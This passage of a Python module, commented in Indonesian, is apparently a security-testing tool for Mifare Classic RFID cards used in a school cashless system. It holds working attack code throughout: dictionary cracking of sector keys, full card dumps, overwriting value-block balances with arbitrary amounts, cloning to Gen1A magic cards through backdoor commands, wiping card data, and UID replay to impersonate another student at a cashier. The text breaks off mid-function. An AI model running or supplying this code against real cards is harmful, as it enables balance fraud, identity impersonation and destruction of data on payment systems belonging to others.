# -*- coding: utf-8 -*-
"""
card.py — Serangan kartu RFID fisik (Mifare Classic).

Hardware yang didukung:
  • ACR122U USB reader (via pyscard)
  • Proxmark3 (via subprocess pm3 CLI)
  • Android NFC + MCT app (via adb)

Operasi:
  - check_hardware()     : deteksi semua reader yang tersedia
  - dump_card()          : baca semua block + key, simpan ke .bin
  - read_balance()       : auto-detect Value Block & decode saldo
  - set_balance()        : edit saldo langsung di kartu
  - clone_to_magic()     : clone ke Magic Card (UID identik)
  - crack_key_dict()     : dictionary attack key dari payloads.json
  - replay_uid()         : write UID baru (UID changeable card)
  - wipe_card()          : hapus semua data (kecuali block 0)
  - proxmark3_autopwn()  : wrapper hf mf autopwn (jika Pm3 tersedia)
  - android_status()     : cek HP Android NFC via ADB

Setiap operasi log ke evidence.
Dari menu pro: [4] Card Attack. Dari menu simple: [1]→[2] Cek Kartu Fisik.
"""

import logging
import os
import struct
import subprocess
import time

from . import core
from .ui import W, info, ok, fail, warn, header, line, subhead, tanya, konfirmasi

logger = logging.getLogger(__name__)

# Lazy imports — pyscard mungkin belum terinstall
_smartcard = None
_smartcard_error = None


def _try_import_smartcard():
    global _smartcard, _smartcard_error
    if _smartcard is not None or _smartcard_error is not None:
        return _smartcard
    try:
        from smartcard.System import readers
        from smartcard.Exceptions import (
            CardConnectionException, NoCardException, ListReadersException
        )
        _smartcard = {
            'readers': readers,
            'NoCardException': NoCardException,
            'CardConnectionException': CardConnectionException,
        }
    except ImportError as e:
        _smartcard_error = str(e)
        logger.warning(f"pyscard tidak tersedia: {e}")
    except Exception as e:
        _smartcard_error = str(e)
        logger.warning(f"Smartcard error: {e}")
    return _smartcard


# ============================================================================
# DEFAULT KEYS (Mifare Classic) — fallback jika payloads.json tidak punya
# ============================================================================

DEFAULT_KEYS = [
    "FFFFFFFFFFFF",  # default factory
    "A0A1A2A3A4A5",  # MIFARE app dir A
    "B0B1B2B3B4B5",  # MIFARE app dir B
    "D3F7D3F7D3F7",  # NFC Forum NDEF
    "000000000000",  # all zeros
    "AABBCCDDEEFF",  # common test
    "1A982C7E459A",  # transport key
    "8FD0A4F256E9",  # MAD key
    "5C8FF9990DA2",  # transport key alt
    "75CCB59C9BED",  # MAD2 key
    "4B791BEA7BCC",  # transport
    "B7BF0C13066E",  # access
]


def _get_default_keys():
    """Ambil keys dari payloads.json kalau ada, fallback ke DEFAULT_KEYS."""
    payloads = core.kb().payload("mifare_keys")
    if payloads and isinstance(payloads, list):
        return [k.upper().replace(" ", "") for k in payloads if isinstance(k, str)]
    return DEFAULT_KEYS


# ============================================================================
# 1. HARDWARE DETECTION
# ============================================================================

def check_hardware():
    """
    Deteksi hardware yang tersedia.
    Return dict: {acr122u: bool, proxmark3: bool, adb: bool, details: dict}
    """
    header("HARDWARE DETECTION", "🔌")
    result = {'acr122u': False, 'proxmark3': False, 'adb': False, 'details': {}}

    # 1. ACR122U / NFC reader via pyscard
    info("Cek 1/3: USB NFC reader (ACR122U)...")
    sc = _try_import_smartcard()
    if sc is None:
        fail(f"pyscard tidak tersedia: {_smartcard_error}")
        info("Install: pip install pyscard")
        result['details']['acr122u_error'] = _smartcard_error or "import failed"
    else:
        try:
            r = sc['readers']()
            if r:
                result['acr122u'] = True
                result['details']['readers'] = [str(x) for x in r]
                ok(f"Reader terdeteksi: {r[0]}")
                if len(r) > 1:
                    info(f"({len(r)} reader total)")
            else:
                warn("Tidak ada reader USB tersambung")
        except Exception as e:
            fail(f"Error scan reader: {e}")
            result['details']['acr122u_error'] = str(e)
    print()

    # 2. Proxmark3
    info("Cek 2/3: Proxmark3...")
    pm3_path = _find_proxmark3()
    if pm3_path:
        result['proxmark3'] = True
        result['details']['proxmark3_path'] = pm3_path
        ok(f"Proxmark3 ditemukan: {pm3_path}")
    else:
        warn("Proxmark3 CLI tidak ditemukan di PATH")
        info("Install dari: https://github.com/RfidResearchGroup/proxmark3")
    print()

    # 3. Android ADB
    info("Cek 3/3: Android ADB...")
    if _has_adb():
        try:
            r = subprocess.run(['adb', 'devices'], capture_output=True,
                                text=True, timeout=3)
            lines = [l for l in r.stdout.splitlines()
                     if l and not l.startswith('List of') and 'device' in l]
            if lines:
                result['adb'] = True
                result['details']['adb_devices'] = lines
                ok(f"Android device terdeteksi: {len(lines)}")
                for l in lines:
                    print(f"      {l}")
            else:
                warn("ADB tersedia tapi tidak ada device tersambung")
                info("Tip: aktifkan USB debugging di HP Android")
        except Exception as e:
            warn(f"adb error: {e}")
    else:
        warn("ADB tidak ditemukan di PATH")
        info("Install: https://developer.android.com/studio/releases/platform-tools")
    print()

    # Summary
    line("=", color=W.WH)
    print(f"  {W.B}RINGKASAN HARDWARE:{W.R}")
    avail = []
    if result['acr122u']: avail.append('ACR122U/NFC reader')
    if result['proxmark3']: avail.append('Proxmark3')
    if result['adb']: avail.append('Android NFC')

    if avail:
        ok(f"Tersedia: {', '.join(avail)}")
    else:
        warn("Tidak ada hardware terdeteksi")
        info("Card attack memerlukan minimal 1 hardware berikut:")
        info("  • ACR122U USB (~Rp 200rb) — paling umum")
        info("  • Proxmark3 (~Rp 500rb-2jt) — paling powerful")
        info("  • HP Android dengan NFC + MCT app — paling murah")
    line("=", color=W.WH)

    core.evidence().event("hardware_check", **result)
    return result


def _find_proxmark3():
    """Cari binary pm3 di PATH."""
    candidates = ['pm3', 'proxmark3', 'pm3.exe', 'proxmark3.exe']
    for cmd in candidates:
        try:
            r = subprocess.run([cmd, '--help'], capture_output=True,
                                text=True, timeout=2)
            if r.returncode == 0 or 'proxmark' in (r.stdout + r.stderr).lower():
                return cmd
        except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
            continue
    return None


def _has_adb():
    try:
        subprocess.run(['adb', 'version'], capture_output=True, timeout=2)
        return True
    except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
        return False


# ============================================================================
# 2. ACR122U / PYSCARD — Low-level helpers
# ============================================================================

def _connect_card():
    """Connect ke kartu pertama yang tersedia. Return connection atau None."""
    sc = _try_import_smartcard()
    if sc is None:
        fail("pyscard belum terinstall (pip install pyscard)")
        return None
    try:
        r = sc['readers']()
        if not r:
            fail("Tidak ada reader USB")
            return None
        conn = r[0].createConnection()
        conn.connect()
        return conn
    except Exception as e:
        fail(f"Tidak bisa konek ke kartu: {e}")
        info("Pastikan kartu sudah ditempel di reader")
        return None


def _send_apdu(conn, apdu_bytes):
    """Kirim APDU command. Return (response_bytes, sw1, sw2)."""
    try:
        data, sw1, sw2 = conn.transmit(list(apdu_bytes))
        return bytes(data), sw1, sw2
    except Exception as e:
        logger.debug(f"APDU error: {e}")
        return b'', 0, 0


def _get_uid(conn):
    """Baca UID kartu via FF CA 00 00 00."""
    data, sw1, sw2 = _send_apdu(conn, [0xFF, 0xCA, 0x00, 0x00, 0x00])
    if sw1 == 0x90:
        return data.hex().upper()
    return None


def _load_key(conn, key_hex, slot=0x00):
    """Load key ke reader. key_hex = string 12 char (6 byte)."""
    key_bytes = bytes.fromhex(key_hex)
    if len(key_bytes) != 6:
        return False
    apdu = [0xFF, 0x82, 0x00, slot, 0x06] + list(key_bytes)
    _, sw1, _ = _send_apdu(conn, apdu)
    return sw1 == 0x90


def _auth_block(conn, block, key_type='A', slot=0x00):
    """Auth ke block dengan key yang sudah di-load. key_type: 'A' (0x60) atau 'B' (0x61)."""
    kt = 0x60 if key_type == 'A' else 0x61
    apdu = [0xFF, 0x86, 0x00, 0x00, 0x05, 0x01, 0x00, block, kt, slot]
    _, sw1, _ = _send_apdu(conn, apdu)
    return sw1 == 0x90


def _read_block(conn, block):
    """Baca 16 byte dari block. Return bytes(16) atau None."""
    apdu = [0xFF, 0xB0, 0x00, block, 0x10]
    data, sw1, _ = _send_apdu(conn, apdu)
    if sw1 == 0x90 and len(data) == 16:
        return data
    return None


def _write_block(conn, block, data):
    """Write 16 byte ke block. Return True/False."""
    if len(data) != 16:
        return False
    apdu = [0xFF, 0xD6, 0x00, block, 0x10] + list(data)
    _, sw1, _ = _send_apdu(conn, apdu)
    return sw1 == 0x90


def _try_auth_with_keys(conn, block, keys=None):
    """Coba auth dengan list key. Return key_hex yang sukses atau None."""
    if keys is None:
        keys = _get_default_keys()
    for key in keys:
        for kt in ['A', 'B']:
            if _load_key(conn, key) and _auth_block(conn, block, kt):
                return key, kt
    return None, None


# ============================================================================
# 3. VALUE BLOCK encoding (Mifare Classic format)
# ============================================================================

def is_value_block(data):
    """Cek apakah 16 byte ini adalah Value Block valid.
    Format: val(4) + ~val(4) + val(4) + addr(1) + ~addr(1) + addr(1) + ~addr(1)
    Return (is_valid: bool, value: int)
    """
    if len(data) != 16:
        return False, 0
    try:
        v1 = struct.unpack('<i', data[0:4])[0]
        v2 = struct.unpack('<i', data[4:8])[0]
        v3 = struct.unpack('<i', data[8:12])[0]
        # v2 harus complement (bitwise NOT) dari v1
        if v1 != v3:
            return False, 0
        if (v1 ^ 0xFFFFFFFF) & 0xFFFFFFFF != v2 & 0xFFFFFFFF:
            return False, 0
        # addr check: byte 12 == byte 14 == ~byte 13 == ~byte 15
        a1, a2, a3, a4 = data[12], data[13], data[14], data[15]
        if a1 != a3 or a2 != a4:
            return False, 0
        if (a1 ^ 0xFF) != a2:
            return False, 0
        return True, v1
    except Exception:
        return False, 0


def build_value_block(value, addr=0):
    """Bangun 16 byte Value Block dari integer + addr."""
    val = struct.pack('<i', value)
    val_inv = struct.pack('<I', (~value) & 0xFFFFFFFF)
    addr_bytes = bytes([addr & 0xFF, (~addr) & 0xFF, addr & 0xFF, (~addr) & 0xFF])
    return val + val_inv + val + addr_bytes


# ============================================================================
# 4. ATTACK: DUMP CARD
# ============================================================================

def dump_card(filename=None):
    """Baca semua block (0-63) + simpan ke .bin. Return path atau None."""
    header("CARD ATTACK 1: DUMP", "📥")

    conn = _connect_card()
    if conn is None:
        return None

    try:
        uid = _get_uid(conn)
        if not uid:
            fail("Gagal baca UID")
            return None

        ok(f"UID: {uid}")
        if filename is None:
            os.makedirs("dumps", exist_ok=True)
            filename = os.path.join("dumps", f"card_{uid}_{int(time.time())}.bin")

        info(f"Output: {filename}")
        info("Membaca 64 block (16 sector × 4 block)...")
        print()

        keys = _get_default_keys()
        dump = bytearray()
        keys_used = {}
        success = 0
        failed = []

        for block in range(64):
            sector = block // 4
            key, kt = _try_auth_with_keys(conn, block, keys)
            if key is None:
                dump.extend(b'\x00' * 16)
                failed.append(block)
                print(f"  Block {block:2d} (S{sector:2d}): {W.RD}AUTH GAGAL{W.R}")
                continue

            data = _read_block(conn, block)
            if data is None:
                dump.extend(b'\x00' * 16)
                failed.append(block)
                print(f"  Block {block:2d} (S{sector:2d}): {W.YL}READ GAGAL (key {key} {kt}){W.R}")
                continue

            dump.extend(data)
            success += 1
            keys_used[block] = (key, kt)
            print(f"  Block {block:2d} (S{sector:2d}): {W.GR}OK{W.R} ({key} {kt}) {data.hex().upper()}")

        with open(filename, 'wb') as f:
            f.write(dump)

        print()
        line("=", color=W.WH)
        ok(f"Dump selesai: {success}/64 block terbaca")
        info(f"File: {filename} ({len(dump)} bytes)")
        if failed:
            warn(f"Block gagal: {failed}")
        line("=", color=W.WH)

        core.evidence().event("card_dump", uid=uid, file=filename,
                              success_blocks=success, failed_blocks=failed,
                              keys_found=len(set(k for k, _ in keys_used.values())))
        return filename

    finally:
        try:
            conn.disconnect()
        except Exception:
            pass


# ============================================================================
# 5. ATTACK: READ BALANCE (auto-detect Value Block)
# ============================================================================

def read_balance(from_file=None):
    """
    Cari Value Block di kartu / file, decode jadi saldo.
    Return list [(block, value), ...].
    """
    header("CARD ATTACK 2: BACA SALDO", "💰")

    if from_file:
        try:
            with open(from_file, 'rb') as f:
                data = f.read()
            info(f"Sumber: {from_file} ({len(data)} bytes)")
            return _scan_value_blocks(data)
        except Exception as e:
            fail(f"Tidak bisa baca file: {e}")
            return []

    # Live read dari kartu
    conn = _connect_card()
    if conn is None:
        return []

    try:
        uid = _get_uid(conn)
        info(f"UID: {uid}")
        info("Scan semua block untuk Value Block format...")
        print()

        keys = _get_default_keys()
        found = []
        for block in range(64):
            if block % 4 == 3:
                continue  # Skip sector trailer
            key, kt = _try_auth_with_keys(conn, block, keys)
            if key is None:
                continue
            d = _read_block(conn, block)
            if d is None:
                continue
            is_val, val = is_value_block(d)
            if is_val:
                found.append((block, val))
                print(f"  Block {block:2d}: {W.GR}Rp {val:,}{W.R}")

        print()
        if found:
            ok(f"Ditemukan {len(found)} Value Block")
        else:
            warn("Tidak ada Value Block standar")
            info("Saldo mungkin disimpan dalam format custom (encrypted/encoded)")

        core.evidence().event("card_read_balance", uid=uid,
                              value_blocks=[(b, v) for b, v in found])
        return found

    finally:
        try:
            conn.disconnect()
        except Exception:
            pass


def _scan_value_blocks(data):
    """Scan bytes untuk Value Block. Return [(block, value), ...]."""
    found = []
    n_blocks = len(data) // 16
    for block in range(min(64, n_blocks)):
        if block % 4 == 3:
            continue
        offset = block * 16
        is_val, val = is_value_block(data[offset:offset + 16])
        if is_val:
            found.append((block, val))
            print(f"  Block {block:2d}: {W.GR}Rp {val:,}{W.R}")
    if found:
        ok(f"Ditemukan {len(found)} Value Block")
    else:
        warn("Tidak ada Value Block standar di file")
    return found


# ============================================================================
# 6. ATTACK: SET BALANCE
# ============================================================================

def set_balance(block, new_value):
    """Tulis Value Block baru ke kartu. Return True/False."""
    header(f"CARD ATTACK 3: UBAH SALDO (Block {block})", "💉")

    conn = _connect_card()
    if conn is None:
        return False

    try:
        uid = _get_uid(conn)
        info(f"UID: {uid}")
        info(f"Block target: {block}")
        info(f"Saldo baru: Rp {new_value:,}")
        print()

        # Baca block lama
        keys = _get_default_keys()
        key, kt = _try_auth_with_keys(conn, block, keys)
        if key is None:
            fail(f"Tidak bisa auth ke block {block}")
            warn("Coba crack key dulu (menu Crack Key)")
            return False

        old_data = _read_block(conn, block)
        is_val, old_val = is_value_block(old_data) if old_data else (False, 0)
        if is_val:
            print(f"  {W.D}Saldo lama: Rp {old_val:,}{W.R}")
        else:
            warn(f"Block {block} bukan Value Block (akan dipaksa overwrite)")

        # Build new value block
        new_block_data = build_value_block(new_value, block)

        # Write
        if not _write_block(conn, block, new_block_data):
            fail("Tulis ke kartu GAGAL")
            return False

        # Verify
        verify = _read_block(conn, block)
        is_val, verify_val = is_value_block(verify) if verify else (False, 0)
        if is_val and verify_val == new_value:
            print()
            line("=", color=W.RD)
            print(f"  {W.RD}{W.B}✗ ATTACK BERHASIL{W.R}")
            print(f"  {W.RD}  Saldo Block {block}: Rp {old_val:,} → Rp {verify_val:,}{W.R}")
            line("=", color=W.RD)
            core.evidence().event("card_set_balance", uid=uid, block=block,
                                  old_value=old_val, new_value=verify_val,
                                  key_used=f"{key} {kt}")
            return True
        else:
            warn(f"Tulis terlihat sukses tapi verifikasi {verify_val} != {new_value}")
            return False

    finally:
        try:
            conn.disconnect()
        except Exception:
            pass


# ============================================================================
# 7. ATTACK: CRACK KEY DICTIONARY
# ============================================================================

def crack_key_dict():
    """Coba semua key dari payloads.json terhadap setiap sector."""
    header("CARD ATTACK 4: CRACK KEY (Dictionary Attack)", "🔑")

    conn = _connect_card()
    if conn is None:
        return {}

    try:
        uid = _get_uid(conn)
        keys = _get_default_keys()
        info(f"UID: {uid}")
        info(f"Keys to try: {len(keys)}")
        info("Test setiap sector (16 sector × 2 key types)...")
        print()

        found_keys = {}  # sector -> {'A': key, 'B': key}
        for sector in range(16):
            block = sector * 4
            sector_keys = {}
            for key in keys:
                for kt in ['A', 'B']:
                    if kt in sector_keys:
                        continue
                    if _load_key(conn, key) and _auth_block(conn, block, kt):
                        sector_keys[kt] = key
                        if 'A' in sector_keys and 'B' in sector_keys:
                            break
                if 'A' in sector_keys and 'B' in sector_keys:
                    break

            if sector_keys:
                found_keys[sector] = sector_keys
                a_disp = sector_keys.get('A', '?'*12)
                b_disp = sector_keys.get('B', '?'*12)
                print(f"  Sector {sector:2d}: KeyA={W.GR}{a_disp}{W.R}  KeyB={W.GR}{b_disp}{W.R}")
            else:
                print(f"  Sector {sector:2d}: {W.RD}TIDAK ADA KEY YANG SUKSES{W.R}")

        print()
        line("=", color=W.WH)
        n_found = len(found_keys)
        if n_found == 16:
            print(f"  {W.RD}{W.B}✗ SEMUA SECTOR BISA DI-AUTH{W.R}")
            print(f"  {W.RD}  Kartu sangat rentan — semua key default{W.R}")
        elif n_found > 0:
            print(f"  {W.YL}{W.B}⚠ {n_found}/16 sector pakai key default{W.R}")
        else:
            print(f"  {W.GR}{W.B}✓ Tidak ada key default yang berhasil{W.R}")
            info("Coba: darkside attack (mfcuk), nested (mfoc), hardnested (Pm3)")
        line("=", color=W.WH)

        core.evidence().event("card_crack_dict", uid=uid,
                              sectors_cracked=n_found,
                              found_keys={str(k): v for k, v in found_keys.items()})
        return found_keys

    finally:
        try:
            conn.disconnect()
        except Exception:
            pass


# ============================================================================
# 8. ATTACK: CLONE TO MAGIC CARD
# ============================================================================

def clone_to_magic(source_dump=None):
    """
    Clone kartu sumber ke Magic Card (UID-changeable).
    source_dump: path .bin (kalau None, dump dulu).
    """
    header("CARD ATTACK 5: CLONE TO MAGIC CARD", "🎭")

    # Phase 1: Dapatkan source dump
    if source_dump is None:
        info("Phase 1: Dump kartu SUMBER")
        input(f"  {W.YL}Tempel kartu SUMBER, lalu tekan Enter...{W.R}")
        source_dump = dump_card()
        if not source_dump:
            return False

    # Load dump
    try:
        with open(source_dump, 'rb') as f:
            data = f.read()
    except Exception as e:
        fail(f"Tidak bisa baca {source_dump}: {e}")
        return False

    if len(data) < 64:
        fail("File dump kurang dari 1 block")
        return False

    src_uid = data[0:4].hex().upper()
    info(f"Source UID: {src_uid}")
    print()

    # Phase 2: Tulis ke target
    info("Phase 2: Tulis ke Magic Card TARGET")
    info("Magic Card = kartu khusus yang UID-nya bisa diubah")
    info("Cari di marketplace: 'CUID', 'UID changeable', 'Magic Mifare'")
    print()
    input(f"  {W.YL}Ganti dengan Magic Card, lalu tekan Enter...{W.R}")

    conn = _connect_card()
    if conn is None:
        return False

    try:
        target_uid = _get_uid(conn)
        if target_uid == src_uid:
            warn("UID target sudah sama — kartu yang sama?")
            if not konfirmasi("Lanjut anyway?"):
                return False

        info(f"Target UID: {target_uid}")
        print()

        # Magic card unlock (CUID): kirim 40 (HALT) lalu 43 untuk masuk magic mode
        # Untuk kartu Gen1A: APDU sebelum write block 0
        info("Mencoba magic unlock (Gen1A)...")
        # PCSC backdoor command — beberapa kartu Magic accept tanpa auth
        unlocked = False
        try:
            _send_apdu(conn, [0xFF, 0x00, 0x00, 0x00, 0x07, 0xD4, 0x42, 0x40])
            time.sleep(0.05)
            _send_apdu(conn, [0xFF, 0x00, 0x00, 0x00, 0x07, 0xD4, 0x42, 0x43])
            unlocked = True
        except Exception as e:
            logger.debug(f"Magic unlock failed: {e}")

        if unlocked:
            ok("Magic mode aktif (Gen1A)")
        else:
            warn("Magic unlock gagal — coba write biasa, bisa berhasil di Gen2 (CUID)")

        # Tulis semua block (termasuk block 0 untuk magic card)
        keys = _get_default_keys()
        written = 0
        failed = []
        for block in range(min(64, len(data) // 16)):
            offset = block * 16
            block_data = data[offset:offset + 16]

            # Block 0: hanya tulis di magic card
            if block == 0:
                if not unlocked:
                    print(f"  Block 0 (UID): {W.YL}skip (bukan magic card){W.R}")
                    continue

            # Skip empty blocks
            if block_data == b'\x00' * 16:
                continue

            # Sector trailer (block n*4+3): jangan ubah jika tidak yakin keys
            is_trailer = (block % 4 == 3)

            key, kt = _try_auth_with_keys(conn, block, keys)
            if key is None and block != 0:
                failed.append(block)
                print(f"  Block {block:2d}: {W.RD}AUTH GAGAL{W.R}")
                continue

            if _write_block(conn, block, block_data):
                written += 1
                marker = "(trailer)" if is_trailer else "(UID)" if block == 0 else ""
                print(f"  Block {block:2d}: {W.GR}WRITE OK{W.R} {marker}")
            else:
                failed.append(block)
                print(f"  Block {block:2d}: {W.RD}WRITE GAGAL{W.R}")

        print()
        line("=", color=W.WH)
        if written > 0:
            print(f"  {W.RD}{W.B}✗ CLONE BERHASIL{W.R}")
            print(f"  {W.RD}  {written} block ditulis dari {src_uid} ke {target_uid}{W.R}")
            if unlocked:
                print(f"  {W.RD}  Block 0 (UID) ikut diubah — clone PERFECT{W.R}")
            else:
                print(f"  {W.YL}  Block 0 tidak bisa diubah (bukan magic card){W.R}")
                print(f"  {W.YL}  Sistem yang validasi UID akan tetap deteksi clone{W.R}")
        if failed:
            warn(f"Block gagal: {failed}")
        line("=", color=W.WH)

        core.evidence().event("card_clone", source_uid=src_uid,
                              target_uid=target_uid, blocks_written=written,
                              magic_unlock=unlocked, failed=failed)
        return written > 0

    finally:
        try:
            conn.disconnect()
        except Exception:
            pass


# ============================================================================
# 9. ATTACK: WIPE / DESTROY CARD
# ============================================================================

def wipe_card(confirm_uid=None):
    """
    Hapus semua data kartu (set semua block ke 00).
    DESTRUCTIVE — sebagai bukti "merusak sistem".
    """
    header("CARD ATTACK 6: WIPE CARD (DESTRUCTIVE)", "💥")

    conn = _connect_card()
    if conn is None:
        return False

    try:
        uid = _get_uid(conn)
        warn(f"INI AKAN MENGHAPUS SEMUA DATA DI KARTU {uid}")
        warn("Tindakan tidak bisa di-undo (kecuali kartu di-restore dari backup)")
        print()

        if confirm_uid is not None and uid != confirm_uid:
            fail(f"UID tidak match (expected {confirm_uid}, got {uid})")
            return False

        if not konfirmasi(f"Yakin wipe kartu {uid}?"):
            info("Dibatalkan")
            return False

        # Backup dulu (auto-dump sebelum wipe)
        info("Backup otomatis sebelum wipe...")
        os.makedirs("dumps", exist_ok=True)
        backup_file = os.path.join("dumps", f"BACKUP_before_wipe_{uid}_{int(time.time())}.bin")

        keys = _get_default_keys()
        backup = bytearray()
        for block in range(64):
            key, kt = _try_auth_with_keys(conn, block, keys)
            if key:
                d = _read_block(conn, block)
                backup.extend(d if d else b'\x00' * 16)
            else:
                backup.extend(b'\x00' * 16)

        with open(backup_file, 'wb') as f:
            f.write(backup)
        ok(f"Backup: {backup_file}")
        print()

        # Wipe (skip block 0 dan sector trailer untuk safety)
        info("Wiping... (skip block 0 dan sector trailer)")
        wiped = 0
        zero_block = b'\x00' * 16

        for block in range(1, 64):
            if block % 4 == 3:
                # Sector trailer — jangan disentuh, bisa brick
                continue

            key, kt = _try_auth_with_keys(conn, block, keys)
            if key is None:
                continue

            if _write_block(conn, block, zero_block):
                wiped += 1
                print(f"  Block {block:2d}: {W.GR}WIPED{W.R}")

        print()
        line("=", color=W.RD)
        print(f"  {W.RD}{W.B}✗ KARTU DI-WIPE{W.R}")
        print(f"  {W.RD}  {wiped} data block dikosongkan{W.R}")
        print(f"  {W.RD}  Sector trailer & block 0 di-preserve (anti-brick){W.R}")
        info(f"  Backup di: {backup_file} (untuk restore via clone)")
        line("=", color=W.RD)

        core.evidence().event("card_wipe", uid=uid, blocks_wiped=wiped,
                              backup_file=backup_file)
        return True

    finally:
        try:
            conn.disconnect()
        except Exception:
            pass


# ============================================================================
# 12. UID REPLAY — Skenario "kartu = identitas saja, saldo di server"
# ============================================================================

def uid_replay():
    """
    Test apakah sistem cashless yang menyimpan saldo DI SERVER (kartu hanya
    pegang UID sebagai identitas) bisa diserang dengan UID replay.

    Flow:
      1. Tap kartu siswa A → baca UID → catat saldo aktual di server
      2. Tulis UID itu ke Magic Card (kosong)
      3. Tap Magic Card di "kasir" (atau tester sendiri) → cek apakah server
         menerima identitas siswa A → debit / lihat saldo

    Verdict:
      - SUKSES (rentan): server tidak validasi keaslian kartu, hanya UID
      - GAGAL (aman)   : server menolak (kartu punya field anti-clone, signed,
                         atau ada server-side anti-replay counter)

    NOTE: bagian "tap di kasir" adalah operasi MANUAL — tool akan pause dan
    memberi instruksi step-by-step.
    """
    header("CARD ATTACK 12: UID REPLAY (Identity-Only Card)", "🧬")

    print(f"""
  {W.B}Skenario yang diuji:{W.R}
    Kartu cashless di sekolah Anda hanya berisi UID (identitas siswa).
    Saldo aktual disimpan di SERVER. Apakah server cukup kuat untuk
    menolak orang yang sengaja membuat kartu palsu dengan UID siswa lain?

  {W.D}Yang Anda butuhkan:{W.R}
    • 1 kartu siswa target (untuk dibaca UID-nya)
    • 1 Magic Card / CUID kosong (kartu yang UID-nya bisa di-edit)
    • Akses ke kasir untuk uji tap (atau tester yang verifikasi via server API)
""")

    if not konfirmasi("Lanjut UID replay test?"):
        return False

    # ── PHASE 1: baca UID kartu sumber ─────────────────────────────────────
    print()
    subhead("Phase 1: Baca UID kartu siswa target")
    input(f"  {W.YL}Tempel kartu SISWA TARGET, lalu tekan Enter...{W.R}")
    conn = _connect_card()
    if conn is None:
        return False
    try:
        src_uid = _get_uid(conn)
        if not src_uid:
            fail("Gagal baca UID")
            return False
        ok(f"UID siswa target: {src_uid}")
    finally:
        try:
            conn.disconnect()
        except Exception:
            pass

    # ── PHASE 2: query server untuk saldo siswa berdasarkan UID ─────────────
    saldo_awal = None
    student_id_via_uid = None
    base_url = None
    print()
    subhead("Phase 2: Cek saldo SERVER untuk UID ini")
    if konfirmasi("Anda punya target server cashless di scope?"):
        targets = core.scope().list_targets()
        if targets:
            print()
            for i, t in enumerate(targets, 1):
                print(f"    [{i}] {t['url']}")
            try:
                idx = int(tanya("Pilih nomor target", "1")) - 1
                if 0 <= idx < len(targets):
                    base_url = targets[idx]['url'].rstrip('/')
            except Exception:
                pass
        if base_url:
            from . import recon as recon_mod
            students = recon_mod.list_students(base_url)
            for s in students or []:
                if not isinstance(s, dict):
                    continue
                # Cocokkan UID (case-insensitive, ignore separator)
                cv = str(s.get('card_id') or s.get('uid') or '').replace(":", "").replace("-", "").upper()
                if cv == src_uid.upper():
                    student_id_via_uid = s.get('id')
                    info(f"Siswa dengan UID {src_uid} → ID {student_id_via_uid}, "
                         f"nama {s.get('name', '?')}")
                    saldo_awal = recon_mod.get_balance(base_url, student_id_via_uid) \
                        if student_id_via_uid is not None else None
                    if saldo_awal is not None:
                        ok(f"Saldo server (sebelum replay): Rp {saldo_awal:,}")
                    break
            if student_id_via_uid is None:
                warn("UID tidak ditemukan di list siswa server.")
                info("(Mungkin server pakai mapping berbeda — tetap lanjut tes replay.)")

    # ── PHASE 3: tulis UID ke Magic Card ──────────────────────────────────
    print()
    subhead("Phase 3: Clone UID ke Magic Card kosong")
    input(f"  {W.YL}Ganti dengan MAGIC CARD KOSONG, lalu tekan Enter...{W.R}")

    # Build minimal block 0: UID + BCC + manufacturer bytes (pad with 0xFF)
    try:
        uid_bytes = bytes.fromhex(src_uid)
    except Exception:
        fail(f"UID format invalid: {src_uid}")
        return False
    if len(uid_bytes) < 4:
        fail("UID terlalu pendek (Mifare Classic butuh 4-byte UID).")
        return False
    bcc = uid_bytes[0]
    for b in uid_bytes[1:4]:
        bcc ^= b
    block0 = bytes(uid_bytes[:4]) + bytes([bcc]) + b'\xFF' * 11

    conn = _connect_card()
    if conn is None:
        return False
    try:
        target_uid_pre = _get_uid(conn)
        info(f"Magic card UID sebelum: {target_uid_pre}")

        # Magic unlock Gen1A
        info("Mencoba magic unlock (Gen1A)...")
        try:
            _send_apdu(conn, [0xFF, 0x00, 0x00, 0x00, 0x07, 0xD4, 0x42, 0x40])
            time.sleep(0.05)
            _send_apdu(conn, [0xFF, 0x00, 0x00, 0x00, 0x07, 0xD4, 0x42, 0x43])
        except Exception:
            pass

        # Tulis block 0 (memerlukan magic mode atau Gen2/CUID)
        if not _write_block(conn, 0, block0):
            # Coba auth dulu dengan default key (untuk Gen2)
            keys = _get_default_keys()
            for key in keys:
                if _load_key(conn, key) and _auth_block(conn, 0, 'A'):
                    if _write_block(conn, 0, block0):
                        break
            else:
                fail("Tulis block 0 gagal — kartu mungkin bukan Magic Card.")
                core.evidence().event("uid_replay",
                                      phase="clone_failed",
                                      src_uid=src_uid)
                return False

        # Verify
        target_uid_post = _get_uid(conn)
        if target_uid_post and target_uid_post.upper() == src_uid.upper():
            ok(f"Magic card UID sekarang: {target_uid_post} (= UID target)")
        else:
            warn(f"UID setelah tulis: {target_uid_post} (!= {src_uid})")
            info("Beberapa reader cache UID — coba lepas-tap ulang.")
    finally:
        try:
            conn.disconnect()
        except Exception:
            pass

    # ── PHASE 4: instruksi uji tap di kasir ───────────────────────────────
    print()
    subhead("Phase 4: Uji impersonasi di kasir (manual)")
    print(f"""
  {W.B}Lakukan langkah berikut secara manual:{W.R}

    1. Bawa Magic Card ini ke kasir / titik tap.
    2. Tap seperti siswa biasa untuk lihat saldo / lakukan transaksi kecil.
    3. Amati: apakah sistem menerima sebagai siswa target?
    4. Kembali ke laptop ini.

  {W.D}Catatan: untuk transaksi nyata, hanya lakukan di sistem milik Anda.{W.R}
""")
    if not konfirmasi("Apakah kasir MENERIMA Magic Card sebagai siswa target?"):
        line("─", color=W.GR)
        print(f"  {W.GR}{W.B}✓ UID REPLAY GAGAL{W.R}")
        print(f"  {W.GR}  Sistem menolak kartu palsu — kemungkinan ada{W.R}")
        print(f"  {W.GR}  validasi tambahan (signed UID, server counter, dll).{W.R}")
        line("─", color=W.GR)
        core.evidence().event("uid_replay", verdict="REJECTED",
                              src_uid=src_uid, server=base_url)
        return False

    # ── PHASE 5: verifikasi saldo via server (kalau ada) ──────────────────
    saldo_akhir = None
    if base_url and student_id_via_uid is not None:
        from . import recon as recon_mod
        time.sleep(0.5)
        saldo_akhir = recon_mod.get_balance(base_url, student_id_via_uid)
        if saldo_akhir is not None:
            info(f"Saldo server (setelah replay): Rp {saldo_akhir:,}")

    print()
    line("─", color=W.RD)
    print(f"  {W.RD}{W.B}✗ UID REPLAY BERHASIL — KARTU BISA DI-IMPERSONATE{W.R}")
    print(f"  {W.RD}  Server cashless memperlakukan UID sebagai identitas{W.R}")
